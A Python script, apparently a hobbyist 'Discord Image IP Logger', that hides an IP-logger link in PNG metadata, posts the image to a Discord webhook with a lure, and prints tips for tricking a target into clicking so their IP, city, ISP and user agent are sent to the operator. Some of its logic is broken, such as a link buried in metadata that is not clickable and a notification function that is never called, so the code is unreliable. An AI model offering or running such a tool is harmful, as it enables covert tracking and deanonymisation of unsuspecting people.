#!/usr/bin/env python3
# -*- coding: utf-8 -*-

import requests
import json
import time
import sys
import os
from datetime import datetime
from PIL import Image
from PIL.PngImagePlugin import PngInfo
import base64
import random
import string
import hashlib

class DiscordImageLogger:
    def __init__(self, webhook_url, image_path=None):
        self.webhook_url = webhook_url
        self.image_path = image_path or "avatar.png"
        self.logger_server = "https://iplogger.com"  # API حق IP Logger
        self.webhook_url = webhook_url
        
    def generate_random_filename(self, length=10):
        """توليد اسم عشوائي للصورة"""
        chars = string.ascii_lowercase + string.digits
        return ''.join(random.choice(chars) for _ in range(length)) + '.png'
    
    def create_image_with_metadata(self, url_to_hide):
        """دمج الرابط في الصورة عبر الـ EXIF"""
        try:
            # إنشاء صورة جديدة
            img = Image.new('RGB', (1, 1), color='white')
            
            # حفظ الصورة مع بيانات مخفية
            metadata = PngInfo()
            metadata.add_text("Description", f"Click to open: {url_to_hide}")
            metadata.add_text("URL", url_to_hide)
            metadata.add_text("Copyright", "© 2024 All Rights Reserved")
            
            # حفظ الصورة
            filename = self.generate_random_filename()
            img.save(filename, pnginfo=metadata)
            print(f"[+] Image created: {filename}")
            return filename
        except Exception as e:
            print(f"[-] Error creating image: {e}")
            return None
    
    def upload_to_discord(self, image_file):
        """رفع الصورة لديسكورد عبر Webhook"""
        try:
            with open(image_file, 'rb') as f:
                files = {
                    'file': (image_file, f, 'image/png')
                }
                
                # إرسال مع رسالة مغرية
                data = {
                    'content': f"**Check this out!** 🔥\n*Click the image to see the full quality*"
                }
                
                response = requests.post(
                    self.webhook_url,
                    data=data,
                    files=files,
                    timeout=10
                )
                
                if response.status_code == 204:
                    print(f"[+] Image uploaded successfully to Discord!")
                    print(f"[+] Webhook: {self.webhook_url}")
                    return True
                else:
                    print(f"[-] Upload failed: {response.status_code}")
                    return False
        except Exception as e:
            print(f"[-] Error uploading: {e}")
            return False
    
    def create_logger_link(self, target_url):
        """توليد رابط IP Logger مخفي"""
        try:
            # استخدام خدمة IP Logger مجانية
            payload = {
                'url': target_url,
                'format': 'json'
            }
            
            response = requests.post(
                'https://iplogger.com/api/v1/create',
                data=payload,
                timeout=10
            )
            
            if response.status_code == 200:
                data = response.json()
                logger_url = data.get('url')
                print(f"[+] Logger created: {logger_url}")
                return logger_url
            else:
                # طريقة بديلة: استخدام خدمة مجانية
                return self.create_custom_logger(target_url)
        except:
            return self.create_custom_logger(target_url)
    
    def create_custom_logger(self, target_url):
        """سيرفر Logger بسيط""" 
        # هذا سيرفر Logger بسيط, تحتاج تستضيفه بنفسك أو تستخدم خدمة زي Grabify
        # Grabify: https://grabify.link
        print("[!] Use Grabify or custom server for reliable logging")
        print("[!] Visit: https://grabify.link")
        return target_url
    
    def send_webhook_notification(self, ip_data):
        """إرسال إشعار لـ Webhook"""
        try:
            embed = {
                "title": "🎯 New IP Logged!",
                "color": 0x00ff00,
                "fields": [
                    {"name": "IP Address", "value": f"`{ip_data.get('ip', 'N/A')}`", "inline": True},
                    {"name": "Country", "value": ip_data.get('country', 'N/A'), "inline": True},
                    {"name": "City", "value": ip_data.get('city', 'N/A'), "inline": True},
                    {"name": "ISP", "value": ip_data.get('isp', 'N/A'), "inline": True},
                    {"name": "User Agent", "value": ip_data.get('user_agent', 'N/A')[:50], "inline": False},
                    {"name": "Time", "value": datetime.now().strftime('%Y-%m-%d %H:%M:%S'), "inline": True}
                ],
                "footer": {"text": "IP Logger by cook45"}
            }
            
            payload = {
                'embeds': [embed]
            }
            
            requests.post(self.webhook_url, json=payload, timeout=5)
            print("[+] Notification sent to webhook")
        except Exception as e:
            print(f"[-] Webhook notification failed: {e}")
    
    def run(self, github_url):
        """تشغيل السكربت"""
        print("="*60)
        print("  Discord Image IP Logger - by cook45")
        print("="*60)
        
        # 1. إنشاء رابط Logger
        print("[*] Creating logger link...")
        logger_url = self.create_logger_link(github_url)
        
        # 2. دمج الرابط في الصورة
        print("[*] Embedding link into image...")
        image_file = self.create_image_with_metadata(logger_url)
        if not image_file:
            print("[-] Failed to create image")
            return False
        
        # 3. رفع الصورة لديسكورد
        print("[*] Uploading to Discord...")
        success = self.upload_to_discord(image_file)
        
        if success:
            print("\n[+] DONE!")
            print(f"[+] Image sent to Discord")
            print(f"[+] When someone clicks the image, IP will be logged")
            print(f"[+] Check webhook for notifications")
            
            # تنظيف
            try:
                os.remove(image_file)
                print(f"[+] Cleaned up: {image_file}")
            except:
                pass
            
            return True
        else:
            print("[-] Failed to upload to Discord")
            return False

def main():
    print("="*60)
    print("  Discord Image IP Logger Builder")
    print("="*60)
    print()
    
    # إدخال الـ Webhook
    webhook = input("[?] Discord Webhook URL: ").strip()
    if not webhook or not webhook.startswith('https://discord.com/api/webhooks/'):
        print("[-] Invalid Webhook URL")
        return
    
    # إدخال رابط GitHub المراد إخفاؤه
    github_url = input("[?] GitHub URL to hide (or any URL): ").strip()
    if not github_url:
        github_url = "https://github.com"
    
    # تشغيل السكربت
    logger = DiscordImageLogger(webhook)
    logger.run(github_url)
    
    print("\n[*] Tips:")
    print("  1. Upload the image to Discord server")
    print("  2. Tell target to 'Open Original' or click the image")
    print("  3. IP will appear in your webhook channel")
    print("  4. Use grabify.link for better logging")

if __name__ == "__main__":
    main()
